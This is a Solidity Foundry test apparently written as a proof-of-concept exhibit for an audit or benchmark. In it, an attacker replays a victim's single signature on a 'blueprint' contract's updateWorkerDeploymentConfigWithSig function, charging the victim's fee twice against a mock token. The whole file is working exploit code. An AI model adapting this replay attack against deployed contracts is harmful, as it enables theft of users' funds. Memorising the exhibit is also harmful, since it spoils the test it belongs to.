// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_268_L07_r1 is ExhibitHarness {
    address internal alice;
    address internal bob;
    bytes32 internal proj;
    bytes32 internal req;

    uint256 internal constant FEE = 1 ether;
    string internal constant CFG = "updated-config";

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_admin_action", 1);

        alice = vm.addr(0xA11CE);
        bob = address(0xB0B);

        _configure();
        _fundAndApprove();
        _register();
        _createAgent();
        bytes memory sig = _sign();

        uint256 beforeBal = mockToken.balanceOf(alice);
        _replay(sig, 2);

        assertEq(beforeBal - mockToken.balanceOf(alice), 2 * FEE, "fee not drained twice");

        // Dust boundary: balance is now below the fee, so another replay must revert.
        vm.prank(bob);
        vm.expectRevert();
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), proj, req, CFG, sig);

        assertLt(mockToken.balanceOf(alice), beforeBal, "victim not drained");
    }

    function _configure() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), FEE);
    }

    function _fundAndApprove() private {
        mockToken.mint(alice, 2.5 ether);
        vm.prank(alice);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _register() private {
        _victim(alice);
        _attacker(bob);
        _protocol(address(blueprint));
    }

    function _createAgent() private {
        proj = keccak256("proj");
        vm.prank(alice);
        req = blueprint.createAgentWithToken(proj, "proposal", workerAddress, "server", address(mockToken));
    }

    function _sign() private returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(proj, CFG, "app.crestal.network");
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        return abi.encodePacked(r, s, v);
    }

    function _replay(bytes memory sig, uint256 times) private {
        vm.startPrank(bob);
        for (uint256 i = 0; i < times; i++) {
            blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), proj, req, CFG, sig);
        }
        vm.stopPrank();
    }
}
